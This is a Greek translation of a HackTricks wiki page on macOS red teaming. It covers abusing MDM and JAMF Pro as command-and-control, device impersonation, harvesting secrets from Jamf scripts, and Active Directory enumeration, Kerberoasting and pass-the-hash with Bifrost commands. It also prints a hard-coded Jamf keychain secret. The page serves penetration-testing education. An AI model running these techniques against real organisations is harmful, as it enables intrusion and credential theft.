# <span class="translation-source-anchor" id="macos-red-teaming"></span>Red teaming σε macOS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>Κατάχρηση MDM

- JAMF Pro: `jamf checkJSSConnection`
- Kandji

Αν καταφέρετε να **παραβιάσετε διαπιστευτήρια διαχειριστή** για να αποκτήσετε πρόσβαση στην πλατφόρμα διαχείρισης, μπορείτε **ενδεχομένως να παραβιάσετε όλους τους υπολογιστές** , διανέμοντας το κακόβουλο λογισμικό σας στα μηχανήματα.

Για red teaming σε περιβάλλοντα MacOS, συνιστάται ιδιαίτερα να κατανοείτε κάπως τον τρόπο λειτουργίας των MDM:


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>Χρήση MDM ως C2

Ένα MDM θα έχει δικαιώματα εγκατάστασης, αναζήτησης ή αφαίρεσης προφίλ, εγκατάστασης εφαρμογών, δημιουργίας τοπικών λογαριασμών διαχειριστή, ορισμού κωδικού υλικολογισμικού, αλλαγής του κλειδιού FileVault...

Για να εκτελέσετε το δικό σας MDM, πρέπει να **υπογράψετε το CSR σας από έναν προμηθευτή**, κάτι που θα μπορούσατε να προσπαθήσετε να εξασφαλίσετε με [**https://mdmcert.download/**](https://mdmcert.download/). Και για να εκτελέσετε το δικό σας MDM για συσκευές Apple, θα μπορούσατε να χρησιμοποιήσετε το [**MicroMDM**](https://github.com/micromdm/micromdm).

Η εγγραφή MDM **δεν** καθιστά αυτόματα το πιστοποιητικό TLS του διακομιστή διαχείρισης έμπιστη αρχή έκδοσης πιστοποιητικών (CA) ούτε παρέχει ταυτότητα υπογραφής εφαρμογών. Αν ο διακομιστής χρησιμοποιεί ιδιωτική CA, τα πιστοποιητικά ρίζας και ενδιάμεσων αρχών πρέπει να παρέχονται στο προφίλ εγγραφής ή σε ξεχωριστό προφίλ εμπιστοσύνης. Η ταυτότητα πελάτη που χρησιμοποιείται για τον έλεγχο ταυτότητας MDM είναι διαφορετικό πιστοποιητικό.<sup>[[7]](#references)</sup>

Ένα προφίλ εγγραφής MDM που έχει ληφθεί (`.mobileconfig`) πρέπει να ανοιχτεί και να εγκριθεί στις **Ρυθμίσεις συστήματος → Γενικά → Διαχείριση συσκευών**. Η απλή τοποθέτησή του σε ένα `.pkg` εγκατεστημένο ως root ή σε ένα ZIP που ανοίχτηκε με το Safari δεν εγγράφει αθόρυβα έναν σύγχρονο Mac. Δείτε τη [συμπεριφορά προφίλ διαμόρφωσης](../macos-auto-start-locations.md#configuration-profiles-mobileconfig).<sup>[[8]](#references)</sup>

Η Αυτοματοποιημένη εγγραφή συσκευής κατά τη διάρκεια του Βοηθού διαμόρφωσης είναι ξεχωριστή διαδικασία. Δείτε την [παράνομη εγγραφή συσκευής άλλου οργανισμού](macos-mdm/enrolling-devices-in-other-organisations.md) για τις διαφορετικές προϋποθέσεις της.<sup>[[9]](#references)</sup>

Ο **agent Orthrus του Mythic** χρησιμοποιεί αυτήν την τεχνική.

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>Ανάπτυξη πακέτου μέσω ελεγχόμενου MDM

Σε έναν **εποπτευόμενο Mac με macOS 26 ή νεότερο**, ο έλεγχος της υπηρεσίας MDM επιτρέπει μια δήλωση `com.apple.configuration.package` στο πεδίο εφαρμογής συστήματος.<sup>[[10]](#references)</sup> Το πακέτο πρέπει να φέρει υπογραφή που μπορεί να επαληθεύσει η συσκευή, αλλά η εφαρμογή του δεν χρειάζεται ξεχωριστή υπογραφή Developer ID: το Gatekeeper δεν ελέγχει τις εφαρμογές που εγκαθίστανται μέσω διαχείρισης συσκευών.<sup>[[11]](#references)</sup> Ένα έμπιστο πιστοποιητικό TLS διακομιστή από μόνο του δεν παρέχει το στον χειριστή το ιδιωτικό κλειδί ή την εξουσιοδότηση υπογραφής που απαιτείται για την υπογραφή του πακέτου.<sup>[[11]](#references)[[12]](#references)</sup>

Δημιουργήστε ένα δοκιμαστικό πακέτο με υπογραφή, υπολογίστε το αποτύπωμά του και δημοσιεύστε τόσο το πακέτο όσο και ένα plist `ManifestURL` μέσω HTTPS. Το manifest χρειάζεται ένα στοιχείο `software-package` με το URL και το SHA-256 του, καθώς και μοναδικά `bundle-identifier` και `bundle-version`.<sup>[[11]](#references)</sup> Στη συνέχεια, στείλτε μια δήλωση πακέτου με αυτό το URL του manifest και το `InstallBehavior.Install` ορισμένο σε `Required`; ελέγξτε το στοιχείο κατάστασης `package.list` για την εγκατάσταση ή τυχόν σφάλματα.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

Μια ελάχιστη δήλωση απαιτούμενης εγκατάστασης, που υποβάλλεται μέσω της υπηρεσίας MDM, έχει την εξής μορφή (αντικαταστήστε το URL και τα δύο UUID).<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>Κατάχρηση του JAMF PRO

Το JAMF μπορεί να εκτελεί **προσαρμοσμένα σκριπτ** (σκριπτ που έχουν αναπτυχθεί από τον διαχειριστή συστήματος), **εγγενή ωφέλιμα φορτία** (δημιουργία τοπικού λογαριασμού, ορισμός κωδικού EFI, παρακολούθηση αρχείων/διεργασιών...) και **MDM** (διαμορφώσεις συσκευών, πιστοποιητικά συσκευών...).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>Αυτοεγγραφή στο JAMF

Μεταβείτε σε μια σελίδα όπως η `https://<company-name>.jamfcloud.com/enroll/` για να δείτε αν έχουν **ενεργοποιήσει την αυτοεγγραφή**. Αν την έχουν ενεργοποιήσει, ενδέχεται να **ζητηθούν διαπιστευτήρια για την πρόσβαση**.

Μπορείτε να χρησιμοποιήσετε το σκριπτ [**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py) για να εκτελέσετε επίθεση password spraying.

Επιπλέον, αφού βρείτε έγκυρα διαπιστευτήρια, ίσως μπορέσετε να δοκιμάσετε με επίθεση ωμής βίας άλλα ονόματα χρηστών με την παρακάτω φόρμα:

![Κατάχρηση του JAMF PRO - Αυτοεγγραφή στο JAMF: Επιπλέον, αφού βρείτε έγκυρα διαπιστευτήρια, ίσως μπορέσετε να δοκιμάσετε με επίθεση ωμής βίας άλλα ονόματα χρηστών με την παρακάτω φόρμα](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>Έλεγχος ταυτότητας συσκευής JAMF

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

Το δυαδικό αρχείο **`jamf`** περιείχε το μυστικό για το άνοιγμα της κλειδοθήκης, το οποίο κατά τον χρόνο της ανακάλυψης ήταν **κοινόχρηστο** σε όλους και ήταν: **`jk23ucnq91jfu9aj`**.<sup>[[5]](#references)</sup>\
Επιπλέον, το jamf **παραμένει** ως **LaunchDaemon** στο **`/Library/LaunchAgents/com.jamf.management.agent.plist`**

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>Κατάληψη συσκευής JAMF

Το **JSS** (Jamf Software Server) **URL** που θα χρησιμοποιήσει το **`jamf`** βρίσκεται στο **`/Library/Preferences/com.jamfsoftware.jamf.plist`**.\
Αυτό το αρχείο ουσιαστικά περιέχει το URL:

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

Έτσι, ένας εισβολέας θα μπορούσε να τοποθετήσει ένα κακόβουλο πακέτο (`pkg`) που **αντικαθιστά αυτό το αρχείο** κατά την εγκατάσταση, ορίζοντας το **URL σε έναν ακροατή C2 του Mythic από έναν παράγοντα Typhon** , ώστε να μπορεί πλέον να καταχραστεί το JAMF ως C2.

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>Πλαστοπροσωπία JAMF

Για να **πλαστοπροσωπήσετε την επικοινωνία** μεταξύ μιας συσκευής και του JMF, χρειάζεστε:

- Το **UUID** της συσκευής: `ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- Την **κλειδοθήκη JAMF** από το: `/Library/Application\ Support/Jamf/JAMF.keychain`, η οποία περιέχει το πιστοποιητικό της συσκευής

Με αυτές τις πληροφορίες, **δημιουργήστε μια εικονική μηχανή** με το **κλεμμένο** **UUID** υλικού και με **απενεργοποιημένο το SIP**, τοποθετήστε την **κλειδοθήκη JAMF,** κάντε **hook** στον **παράγοντα** Jamf και υποκλέψτε τις πληροφορίες του.

#### <span class="translation-source-anchor" id="secrets-stealing"></span>Υποκλοπή μυστικών

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>ένα</p></figcaption></figure>

Μπορείτε επίσης να παρακολουθείτε τη θέση `/Library/Application Support/Jamf/tmp/` για **προσαρμοσμένα σκριπτ** που ενδέχεται να θέλουν να εκτελέσουν οι διαχειριστές μέσω του Jamf, καθώς **τοποθετούνται εδώ, εκτελούνται και αφαιρούνται**. Αυτά τα σκριπτ **ενδέχεται να περιέχουν διαπιστευτήρια**.

Ωστόσο, τα **διαπιστευτήρια** ενδέχεται να μεταβιβάζονται σε αυτά τα σκριπτ ως **παράμετροι**, οπότε θα χρειαστεί να παρακολουθείτε την εντολή `ps aux | grep -i jamf` (χωρίς καν να είστε root).

Το σκριπτ [**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py) μπορεί να εντοπίζει την προσθήκη νέων αρχείων και νέα ορίσματα διεργασιών.

### <span class="translation-source-anchor" id="macos-remote-access"></span>Απομακρυσμένη πρόσβαση στο macOS

Και επίσης σχετικά με τα «ειδικά» **πρωτόκολλα** **δικτύου** του **macOS** :


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## Active Directory

Σε ορισμένες περιπτώσεις θα διαπιστώσετε ότι ο **υπολογιστής MacOS είναι συνδεδεμένος σε ένα AD**. Σε αυτό το σενάριο, θα πρέπει να δοκιμάσετε να **απαριθμήσετε** το Active Directory όπως συνηθίζετε. Βρείτε λίγη **βοήθεια** στις ακόλουθες σελίδες:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

Ένα **τοπικό εργαλείο του macOS** που μπορεί επίσης να σας βοηθήσει είναι το `dscl`:

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

Υπάρχουν επίσης ορισμένα εργαλεία για το MacOS που απαριθμούν αυτόματα το AD και επιτρέπουν την εξερεύνηση του Kerberos:

- [**Machound**](https://github.com/XMCyber/MacHound): Το MacHound είναι μια επέκταση του εργαλείου ελέγχου Bloodhound, η οποία επιτρέπει τη συλλογή και την εισαγωγή σχέσεων του Active Directory σε κεντρικούς υπολογιστές MacOS.<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost): Το Bifrost είναι ένα έργο Objective-C σχεδιασμένο για αλληλεπίδραση με τα API krb5 του Heimdal στο macOS. Στόχος του έργου είναι να διευκολύνει τις δοκιμές ασφάλειας γύρω από το Kerberos σε συσκευές macOS, χρησιμοποιώντας εγγενή API, χωρίς να απαιτείται άλλο πλαίσιο ή πακέτα στο σύστημα-στόχο.
- [**Orchard**](https://github.com/its-a-feature/Orchard): Εργαλείο JavaScript for Automation (JXA) για την απαρίθμηση του Active Directory.

### <span class="translation-source-anchor" id="domain-information"></span>Πληροφορίες τομέα

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>Χρήστες

Οι τρεις τύποι χρηστών MacOS είναι:

- **Τοπικοί χρήστες** — Διαχειρίζονται από την τοπική υπηρεσία OpenDirectory και δεν συνδέονται με κανέναν τρόπο με το Active Directory.
- **Χρήστες δικτύου** — Παροδικοί χρήστες του Active Directory που χρειάζονται σύνδεση με τον διακομιστή DC για έλεγχο ταυτότητας.
- **Κινητοί χρήστες** — Χρήστες του Active Directory με τοπικό αντίγραφο ασφαλείας των διαπιστευτηρίων και των αρχείων τους.

Οι τοπικές πληροφορίες για τους χρήστες και τις ομάδες αποθηκεύονται στον φάκελο _/var/db/dslocal/nodes/Default._\
Για παράδειγμα, οι πληροφορίες για τον χρήστη με το όνομα _mark_ αποθηκεύονται στο _/var/db/dslocal/nodes/Default/users/mark.plist_ , ενώ οι πληροφορίες για την ομάδα _admin_ βρίσκονται στο _/var/db/dslocal/nodes/Default/groups/admin.plist_.

Εκτός από τις ακμές HasSession και AdminTo, το **MacHound προσθέτει τρεις νέες ακμές** στη βάση δεδομένων του Bloodhound:<sup>[[2]](#references)</sup>

- **CanSSH** - οντότητα που επιτρέπεται να συνδεθεί στον κεντρικό υπολογιστή μέσω SSH
- **CanVNC** - οντότητα που επιτρέπεται να συνδεθεί στον κεντρικό υπολογιστή μέσω VNC
- **CanAE** - οντότητα που επιτρέπεται να εκτελεί σκριπτ AppleEvent στον κεντρικό υπολογιστή

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

Περισσότερες πληροφορίες στο [https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="computer-password"></span>Κωδικός πρόσβασης Computer$

Ανάκτηση κωδικών πρόσβασης με:

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

Είναι δυνατή η πρόσβαση στον κωδικό πρόσβασης **`Computer$`** μέσα από την κλειδοθήκη συστήματος.

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>Υπέρβαση του Pass-the-Hash

Λήψη ενός TGT για συγκεκριμένο χρήστη και υπηρεσία:

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

Μόλις συλλεχθεί το TGT, είναι δυνατή η εισαγωγή του στην τρέχουσα συνεδρία με:

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

Με τα εισιτήρια υπηρεσίας που αποκτήθηκαν, είναι δυνατό να δοκιμάσετε την πρόσβαση σε κοινόχρηστους πόρους άλλων υπολογιστών:

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>Πρόσβαση στην κλειδοθήκη

Η κλειδοθήκη πιθανότατα περιέχει ευαίσθητες πληροφορίες, οι οποίες, αν αποκτηθούν χωρίς να εμφανιστεί κάποιο μήνυμα προτροπής, θα μπορούσαν να βοηθήσουν στην πρόοδο μιας άσκησης red team:


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>Εξωτερικές υπηρεσίες

Το Red Teaming σε MacOS διαφέρει από το συνηθισμένο Red Teaming σε Windows, καθώς συνήθως **το MacOS είναι ενσωματωμένο απευθείας με διάφορες εξωτερικές πλατφόρμες**. Μια συνηθισμένη διαμόρφωση του MacOS είναι η πρόσβαση στον υπολογιστή με **διαπιστευτήρια συγχρονισμένα μέσω OneLogin και η πρόσβαση σε διάφορες εξωτερικές υπηρεσίες** (όπως github, aws...) μέσω OneLogin.

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>Διάφορες τεχνικές Red Team

### Safari

Όταν γίνεται λήψη ενός αρχείου στο Safari, αν πρόκειται για «ασφαλές» αρχείο, αυτό **ανοίγει αυτόματα**. Για παράδειγμα, αν **κάνετε λήψη ενός αρχείου zip**, αυτό αποσυμπιέζεται αυτόματα:<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Πήγα για μήλα: Ασκήσεις Red Team σε περιβάλλοντα macOS το 2021 - Cedric Owens (DEF CON 29)](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [Παρουσιάζουμε το MacHound: Μια λύση για επιθέσεις σε macOS που βασίζονται στο Active Directory](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [its-a-feature - Εντολές απαρίθμησης τομέα (ισοδύναμα των dscl / net / ldapsearch)](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [Ελάτε στη σκοτεινή πλευρά, έχουμε Apple: Κάνοντας κακόβουλη τη διαχείριση του macOS](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0: «Η οπτική των επιτιθέμενων στις διαμορφώσεις Jamf» - Luke Roberts / Calum Hall](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [Ανακάλυψη Active Directory με Mac - its-a-feature](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — Διαχείριση πιστοποιητικών για υπηρεσίες διαχείρισης συσκευών και συσκευές](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — Χρήση προφίλ διαμόρφωσης σε Mac](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — Ανάπτυξη προφίλ εγγραφής στη διαχείριση συσκευών](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — Δήλωση πακέτου](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — Εγκατάσταση πακέτων](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — Ταυτότητες](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
